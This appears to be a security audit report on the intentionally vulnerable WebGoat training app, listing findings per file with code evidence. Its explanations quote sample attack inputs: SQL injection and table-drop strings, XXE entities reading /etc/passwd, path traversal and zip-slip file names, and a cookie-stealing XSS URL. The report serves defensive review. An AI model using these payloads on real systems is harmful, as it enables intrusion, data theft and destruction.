## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [LOW] Hardcoded static password salts
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14-15`
- **CWE**: CWE-759
- **Evidence**:
```
public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: The salts are hardcoded, static constants. Any attacker with access to the codebase (or the compiled artifact) knows the salts for all users, defeating the purpose of per-user salted password hashing and enabling precomputed/rainbow-table attacks against hashed passwords. Note: this constant appears intentionally placed as part of the WebGoat training lesson (deliberately insecure values), but it is still a hardcoded crypto parameter that should live in secure configuration.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Broken access control — user listing and creation lack authorization checks
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33-59, 76-88`
- **CWE**: CWE-862
- **Evidence**:
```
@GetMapping(path = {"access-control/users"})
public ModelAndView listUsers() {
  ...
  List<User> allUsers = userRepository.findAllUsers();
```
```
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
```
- **Explanation**: `listUsers()`, `usersService()`, and `addUser()` never verify the caller's identity, role, or admin status — unlike `usersFixed()`, which demonstrates the correct pattern (`currentUser.isAdmin()`). Any authenticated (and possibly unauthenticated, depending on global config) user can enumerate all accounts via `GET /access-control/users` (with JSON content-type) and create arbitrary accounts, including admin-flagged ones, via `POST /access-control/users` by simply submitting a crafted JSON body (`{"username":"x","password":"y","admin":true}`). This is a mass-assignment/IDOR-style missing function-level access control allowing privilege escalation.

### [MEDIUM] Hardcoded password salt exposes credential material
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:7-8, 43`
- **CWE**: CWE-798
- **Evidence**:
```
import static org.owasp.webgoat.lessons.missingac.MissingFunctionAC.PASSWORD_SALT_ADMIN;
import static org.owasp.webgoat.lessons.missingac.MissingFunctionAC.PASSWORD_SALT_SIMPLE;
...
displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
```
- **Explanation**: Password salts are hardcoded constants (`PASSWORD_SALT_SIMPLE`/`PASSWORD_SALT_ADMIN`) and are passed into `DisplayUser` objects rendered to clients, meaning password hash/salt material for every user is exposed in API responses. Combined with the salt being static and source-visible, an attacker who obtains the password hashes can conduct efficient offline dictionary/brute-force attacks against all users, with admin accounts trivially identifiable via the admin salt.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [HIGH] Open Redirect via attacker-controlled `url` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into a Spring `redirect:` view name with no validation against an allowlist of trusted origins. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.example.com/phish` that redirects victims to a malicious site, enabling phishing campaigns that abuse the trusted application's domain, or bypassing URL-filtering/anti-phishing defenses that rely on referer/destination checks. Impact includes credential harvesting via spoofed login pages and malicious payload delivery under a legitimate domain.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path Traversal in file upload via `fullName` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51-53`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The `fullName` parameter is attacker-controlled and used directly to construct the destination `File` without any sanitization or canonical-path check *before* writing. By supplying a value such as `../../../../../etc/passwd` or `..\\..\\evil.jsp`, an attacker traverses out of the per-user upload directory and writes arbitrary file content anywhere the application process has write permissions (e.g., overwriting config files, dropping files into web-served directories for remote code execution). The `attemptWasMade()` check only runs *after* the file has already been written, so the traversal succeeds regardless of the outcome.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Incomplete path traversal protection via naive blacklist filter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only mitigation against path traversal is removing the literal string `../` from the `fullNameFix` parameter. This blacklist is trivially bypassable: `....//` collapses to `../` after replacement, and encoded variants (e.g. `..%2f` depending on the base class's file handling) also evade it. An attacker can therefore upload a file to arbitrary filesystem locations writable by the WebGoat process (e.g. `fullNameFix=....//....//etc/cron.d/payload`) or use `..\\` on Windows, leading to arbitrary file write and potential remote code execution. The GET endpoint `/PathTraversal/profile-picture-fix` similarly serves files based on user-controlled paths without canonicalization, enabling arbitrary file read. Note: as a WebGoat lesson endpoint this may be intentionally vulnerable, but the weakness itself is real and exploitable.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal in image retrieval via URL-encoded `id` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93-101`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
try {
  var id = request.getParameter("id");
  var catPicture =
      new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The blacklist check operates on the raw query string (`getQueryString()`), which is not URL-decoded. An attacker can send `?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret` — the raw string contains no `..` or `/`, but `request.getParameter("id")` decodes it to `../../path-traversal-secret`, so `new File(catPicturesDirectory, id + ".jpg")` resolves outside the intended directory. Arbitrary file reads (appended with `.jpg`) are possible, e.g. reading the secret file placed one directory up, or any other `.jpg`-suffixed file. On Windows, `id=C:/...` also bypasses since only `/` and `..` are filtered but a drive-letter absolute path bypasses the base directory. Impact: arbitrary file disclosure from the server filesystem.

### [MEDIUM] Directory listing disclosure in file-not-found response
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114-118`
- **CWE**: CWE-538
- **Evidence**:
```java
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the requested file does not exist, the endpoint returns the full listing of the parent directory of the resolved path. Combined with the traversal above (or even a normal nonexistent `id`), an attacker can enumerate filenames in arbitrary directories that resolve from `catPicturesDirectory`, revealing sensitive file names (e.g., the secret file, configuration files) to aid further attacks.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip – arbitrary file write via unvalidated zip entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-22
- **Evidence**:
```
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The zip entry name is used directly to build the destination path without canonicalization or a containment check. A malicious archive containing entries like `../../../../etc/passwd`, `../../../startup.bat`, or `../../../../.ssh/authorized_keys` escapes the temporary directory and allows the authenticated attacker to overwrite or create arbitrary files with the server process's privileges, potentially leading to remote code execution (e.g., overwriting cron jobs, startup scripts, or application files such as `.jsp`). The correct fix is to validate that the normalized destination path remains within the extraction directory before copying.

### [MEDIUM] Path traversal in uploaded file name used to write the zip
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72-73`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: The client-controlled original filename is resolved directly against the temp directory. A filename such as `../../evil.zip` causes the uploaded archive to be written outside the intended directory, overwriting arbitrary files writable by the application. Only the extension is checked (line 58), not path separators. Use `FilenameUtils.getName()` / a canonicalized base name before resolving.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Authentication bypass via forgeable unsigned session cookie
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87-103`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature)
- **Evidence**:
```java
private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
        cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
        // for providing some instructive guidance, we won't return 4xx error here
        return failed(this).output(e.getMessage()).build();
    }
    if (users.containsKey(cookieUsername)) {
        if (cookieUsername.equals(ATTACK_USERNAME)) {
          return success(this).build();
        }
```
- **Explanation**: The `spoof_auth` cookie is the sole authentication credential and carries no MAC/signature binding it to the server. `EncDec.decode()` is a reversible encoding only, so any attacker who learns the encoding scheme (or observes any user's cookie, which is echoed back in the response at line 80) can craft a cookie encoding `tom` and be authenticated as that user. Impact: complete authentication bypass / user impersonation for any account in the `users` map. A secure design would use a signed token (HMAC or JWT with verification) or server-side session IDs.

### [LOW] Reflection of raw exception message in response
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:93`
- **CWE**: CWE-209 (Information Exposure Through an Error Message)
- **Evidence**:
```java
} catch (Exception e) {
    // for providing some instructive guidance, we won't return 4xx error here
    return failed(this).output(e.getMessage()).build();
}
```
- **Explanation**: The raw exception message from decoding attacker-controlled cookie input is returned in the HTTP response. Depending on `EncDec`'s implementation, this can leak implementation details (encoding algorithm, internal class names, stack details) that aid an attacker in forging valid cookies. Internal error details should be logged, not returned to the client.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [MEDIUM] Cookie value protected by reversible custom encoding instead of cryptography
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-40`
- **CWE**: CWE-327
- **Evidence**:
```
String encoded = value.toLowerCase() + SALT;
encoded = revert(encoded);
encoded = hexEncode(encoded);
return base64Encode(encoded);
```
- **Explanation**: The "encoding" is just salted base64-of-hex-of-reversed string — fully reversible with no keyed secret (HMAC) or encryption. The salt is generated at runtime with `RandomStringUtils.randomAlphabetic(10)` (not cryptographically secure, not keyed, and unknown to the verifier anyway since `decode` never checks it — it merely strips it). An attacker who obtains one encoded cookie value can decode it, change the contents (e.g., spoof a session/admin cookie value in the Spoof Cookie lesson), re-apply the same reversible transformations, and produce a validly "encoded" forged cookie. If this value is used for authentication or authorization decisions, it constitutes cookie tampering / broken access control. A proper design would use an HMAC with a server-side secret or authenticated encryption.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via unsanitized user input in query construction
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into a SQL string and executed via `statement.executeQuery()`. An attacker can supply input such as `Smith' union select userid,user_name,password,cookie,cookie,cookie,userid from user_system_data --` to bypass the WHERE clause, extract arbitrary data from other tables (e.g., `user_system_data` containing credentials), or, depending on driver/database capabilities, execute stacked/attacker-injected statements. Impact: full read access to the application database and potential authentication bypass.

Note: this is intentional for the WebGoat training lesson, but as written the code is an exploitable SQL injection.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection via string concatenation in user-supplied parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `action_string` request parameter is concatenated directly into the SQL query and executed with `Statement.executeQuery()`. An attacker can inject arbitrary SQL, e.g. `%' UNION SELECT ... --` to extract data from other tables, or `'; DROP TABLE access_log; --` to destroy data (the lesson's intended goal — dropping the table — demonstrates the impact). Even though this is a training lesson, it is a real, exploitable injection in a live endpoint.

### [LOW] Reflected exception message in HTTP output (information disclosure / possible XSS)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:79-82`
- **CWE**: CWE-209
- **Evidence**:
```
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
```
- **Explanation**: Raw database exception messages (and at line 91 generic exception messages) are reflected back into the response without encoding. Since the attacker controls parts of the query, DB error text can leak schema details, and if the exception message contains attacker-controlled markup it may be rendered by the client (the output is embedded as HTML in the response).

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via unparameterized user input in query string
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: The `userid` request parameter (`accountName`) is concatenated directly into the SQL query string, while only `login_count` is bound as a parameter. An attacker can supply arbitrary SQL in `userid` (e.g., `userid=1 or 1=1` or a UNION/stacked payload), since the resulting string is executed via `query.executeQuery()`. This allows full manipulation of the query against `user_data`, enabling extraction or modification of arbitrary rows depending on driver capabilities. Additionally, attacker-controlled values (`login_count`, query results) are reflected unescaped in the response output (lines 61, 82-90, 97, 104), enabling reflected XSS, and raw `SQLException` messages are returned to the client (line 104), aiding further exploitation.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection in user-supplied query parameters
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: `name` and `auth_tan` come directly from the HTTP request and are concatenated into the SQL query without parameterization. An attacker can close the quote and inject arbitrary SQL (e.g., `name=' OR '1'='1' --` or UNION-based payloads to read any table), bypassing the authentication check and extracting confidential data from the database. Intentional in WebGoat's lesson design, but as shipped the endpoint is exploitable.

### [MEDIUM] SQL Injection in logging via second-order injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137-142`
- **CWE**: CWE-89
- **Evidence**:
```
String logQuery =
    "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";
...
statement.executeUpdate(logQuery);
```
- **Explanation**: The raw user input (query) is logged via string concatenation into an INSERT statement. Although quotes are replaced with `"`, an attacker can still inject via double quotes when the DB treats `"` as an identifier/escape context, or via crafted input to alter the logged statement (stacked queries depending on driver), corrupting the audit log or executing additional statements. A PreparedStatement should be used.

### [LOW] Reflected SQL error messages to user
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:88-90`
- **CWE**: CWE-209
- **Evidence**:
```
return failed(this)
    .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
    .build();
```
- **Explanation**: The raw `SQLException` message is returned to the client, leaking database schema, table names, and query details that aid exploitation of the SQL injection above.

### [LOW] Reflected XSS via database values in generated HTML table
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:110,118`
- **CWE**: CWE-79
- **Evidence**:
```
table.append("<th>" + resultsMetaData.getColumnName(i) + "</th>");
...
table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: Database values are embedded into HTML without encoding. An attacker who can control stored data (e.g., via the SQL injection above inserting `<script>` payloads into employees) achieves stored XSS when the result table is rendered in another user's browser.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection via string concatenation in user-supplied parameters
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters (POST `/SqlInjection/attack9`) are concatenated directly into a SQL statement executed against the database, with no parameterization or sanitization. An attacker can inject arbitrary SQL (e.g., `name=x'; UPDATE employees SET salary = 999999 WHERE auth_tan = '3SL99A' --` and a matching `auth_tan` payload), allowing data exfiltration, modification, or deletion of the lesson database contents. While this is an intentionally vulnerable training endpoint, the code as written constitutes an exploitable SQL injection. Note: the intentional lesson design aside, a prepared statement with parameters would be the correct fix in any non-lesson context.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Unsafe XStream deserialization of attacker-controlled input (RCE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
public @ResponseBody AttackResult completed(@RequestParam String payload) {
  XStream xstream = new XStream();
  ...
  contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The `payload` request parameter is deserialized with a default-configured XStream instance with no type allow-list (no `XStream.addPermission`/`denyTypes` hardening). XStream versions affected by CVE-2013-7285 and subsequent bypasses (e.g., CVE-2020-26217, CVE-2021-21344…) allow a crafted XML document instantiating arbitrary gadget classes (e.g., dynamic-proxy-based or `ProcessBuilder`-based gadgets), leading to unauthenticated remote code execution in the context of the application server. The string sanitization (stripping `+`, `\r`, `\n`, etc.) provides no security, as it does not restrict the XML element names or types that XStream will instantiate. An attacker simply POSTs a malicious XML payload to `/VulnerableComponents/attack1` to achieve RCE.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS — unsanitized user input reflected in response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
.output(cart.toString())
```
- **Explanation**: The attacker-supplied request parameter `field1` is concatenated directly into an HTML string that is returned in the response body via `output(cart.toString())` without any HTML encoding or output escaping. An attacker can craft a URL such as `/CrossSiteScripting/attack5a?QTY1=1&QTY2=0&QTY3=0&QTY4=0&field1=<script>alert(document.cookie)</script>&field2=x` and, when a victim clicks it, the injected script executes in the victim's browser session on the WebGoat origin (reflected XSS), enabling cookie/session theft or actions performed as the victim. The regex `XSS_PATTERN` only checks whether the payload *matches* a specific `<script>alert(...)</script>` shape to grade the lesson — it does not sanitize or encode the input, and it is trivially bypassed (e.g., `<img src=x onerror=alert(1)>`, or `<script>alert(1)</script>` without semicolon variations) while the payload is still rendered. Note: this is the intended vulnerability of the WebGoat lesson, but it remains an exploitable reflected XSS in the running application.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection via unsecured XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint parses attacker-controlled XML (`commentStr` from the POST body) with external entity processing enabled — the `false` argument passed to `parseXml` disables secure/XXE-safe parsing (i.e., DTDs/external entities are allowed). An attacker can submit a crafted XML document containing an external entity referencing a local file (e.g., `file:///.../XXE/<user>/secret.txt`, or any file readable by the WebGoat process) or performing an out-of-band request to a server they control (WebWolf), enabling local file disclosure and SSRF. Impact: arbitrary local file read on the server, potential internal network interaction. The vulnerability should be remediated by hardening the parser (disallow DTDs and external entities) rather than relying on the lesson context.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection when hardening flag is disabled
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-83`
- **CWE**: CWE-611
- **Evidence**:
```
var xif = XMLInputFactory.newInstance();

// TODO fix me disabled for now.
if (securityEnabled) {
  xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
  xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
}

var xsr = xif.createXMLStreamReader(new StringReader(xml));

var unmarshaller = jc.createUnmarshaller();
return (Comment) unmarshaller.unmarshal(xsr);
```
- **Explanation**: The `XMLInputFactory` only disables external DTD/Schema access when `securityEnabled` is `true`. When callers pass `false` (or when the hardening is removed, as the TODO suggests it may be), the XML parser accepts attacker-controlled XML from `parseXml`'s `xml` parameter with external entity resolution enabled. An attacker can submit a comment containing a DOCTYPE with an external entity (e.g., `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`) to read local files, perform SSRF against internal services via `http://` entities, or cause denial of service via entity expansion ("billion laughs"). The safe configuration is to unconditionally set `ACCESS_EXTERNAL_DTD` and `ACCESS_EXTERNAL_SCHEMA` to `""`, and additionally disable DTD support entirely (`xif.setProperty(XMLInputFactory.SUPPORT_DTD, false)`).

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts a user-controlled XML body and parses it via `comments.parseXml(commentStr, false)` with external entities enabled (the `false` flag is the "allow XXE" switch in WebGoat's lesson design). An attacker can submit XML containing an external entity (e.g. `<!DOCTYPE ... <!ENTITY xxe SYSTEM "file:///">`) to read arbitrary local files or perform SSRF against internal services; the parsed entity content ends up in the stored `Comment` (`comments.addComment(comment, user, false)`), making it visible to other users (stored data exfiltration). While this is the intentional vulnerability of the lesson, the code as written constitutes a real, exploitable XXE.

### [MEDIUM] Verbose Exception Stack Trace Returned in Response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209
- **Evidence**:
```
String error = ExceptionUtils.getStackTrace(e);
attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
```
- **Explanation**: Internal exception stack traces (from XML parsing failures) are returned directly in the HTTP response, disclosing internal implementation details (file paths, library versions, parser configuration) that help an attacker craft and debug XXE payloads against the vulnerable XML parser above.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an arbitrary, user-supplied XML string and parses it with external entities enabled (the `false` flag disables secure processing, allowing DTDs and external entities). An attacker can supply a payload such as `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment><text>&xxe;</text></comment>` to read local files (the endpoint even echoes the parsed text back), or perform SSRF / out-of-band data exfiltration via external HTTP entities (as the sample DTD at line 83–88 demonstrates). Impact: arbitrary local file read and server-side request forgery. Fix: reject DTDs/external entities in the parser regardless of lesson context.

### [LOW] Verbose Exception Stack Trace Returned to Client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60-62`
- **CWE**: CWE-209
- **Evidence**:
```java
error = ExceptionUtils.getStackTrace(e);
...
return failed(this).output(error).build();
```
- **Explanation**: Full Java stack traces from XML parsing failures are returned in the HTTP response, disclosing internal class names, file paths, and library versions that help an attacker fingerprint the server and refine XXE payloads.

_Note:_ This file is part of the WebGoat training application, where the XXE is an intentional lesson; the findings above reflect the code as written.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal via attacker-controlled filename in file upload
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: `multipartFile.getOriginalFilename()` is fully attacker-controlled (the filename in the multipart request is set by the client) and is resolved against the user's directory without any normalization or validation. A filename like `../../etc/cron.d/evil`, `../../../webapps/app.jsp`, or `..\..\..\evil.exe` escapes the per-user upload directory, allowing arbitrary file write anywhere the application process can access. `Files.deleteIfExists` also allows deleting arbitrary files by supplying a traversal filename. Impact: remote code execution (e.g., writing into web roots, startup directories, or cron dirs) and arbitrary file deletion. Fix: normalize the resolved path and verify it `startsWith(destinationDir.toPath())`, or use only the base filename (`FilenameUtils.getName`).

### [LOW] Server filesystem path disclosure endpoint
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:68`
- **CWE**: CWE-200
- **Evidence**:
```java
@RequestMapping(
    path = "/file-server-location",
    consumes = ALL_VALUE,
    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: The endpoint returns the server's configured upload directory path with no visible access restriction, disclosing internal filesystem layout to any caller. This aids exploitation of the path-traversal issue above by letting attackers craft exact traversal targets.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Plaintext password storage via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-261 (Weak Encoding for Password) / CWE-916
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: Passwords are compared and stored without any hashing — they are handled in plaintext. Any database read access (SQL injection elsewhere, backup leak, log dump) exposes every user's password verbatim, and credentials are reusable against other systems. A proper encoder such as `BCryptPasswordEncoder` should be used.

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled, an attacker can craft a page that submits authenticated state-changing requests (e.g., user registration, password change, file posting) on behalf of a logged-in victim via their session cookie. Combined with `defaultSuccessUrl`/form-login and cookie-based sessions, any POST from another origin is accepted. CSRF should be enabled with cookie/`SameSite` hardening, and any intentionally stateless endpoints (e.g., `/requests` mail catcher) should be excluded narrowly instead.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [HIGH] Sensitive actuator endpoints exposed with full details
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-16 (Improper Configuration) / CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `/env` and `/configprops` actuator endpoints are exposed over the web without any indication of restricting access. `/env` reveals all environment variables and properties — including resolved secrets such as `WEBGOAT_KEYSTORE_PASSWORD`, the OAuth `client-secret`, and any other credentials supplied via the environment — and `/configprops` dumps the full configuration. Combined with `spring.web.error.include-stacktrace=always`, an unauthenticated attacker can harvest sensitive configuration data and internal details to further attacks (e.g., credential theft, path discovery).

### [MEDIUM] Stack traces disclosed to clients on errors
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Information Exposure Through an Error Message)
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Every error response includes full Java stack traces to any client, including unauthenticated ones. This leaks internal package structure, class names, file paths, framework versions, and potentially sensitive values embedded in exception messages, aiding exploitation of other vulnerabilities.

### [MEDIUM] Hardcoded default keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The TLS keystore password defaults to the well-known value `password`, and the keystore itself is bundled at `classpath:goatkeystore.pkcs12`. An attacker who obtains the application artifact can extract the private key. If TLS is enabled without overriding the environment variable, the deployed key material is trivially compromised.

### [LOW] TLS disabled by default
- **File**: `src/main/resources/application-webgoat.properties:16`
- **CWE**: CWE-319 (Cleartext Transmission of Sensitive Information)
- **Evidence**:
```
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
```
- **Explanation**: HTTPS is off unless explicitly enabled, so sessions, credentials, and lesson data are transmitted in cleartext by default, allowing network attackers to intercept or hijack sessions (e.g., steal the `JSESSIONID`).

## src/main/resources/lessons/jwt/js/jwt-refresh.js
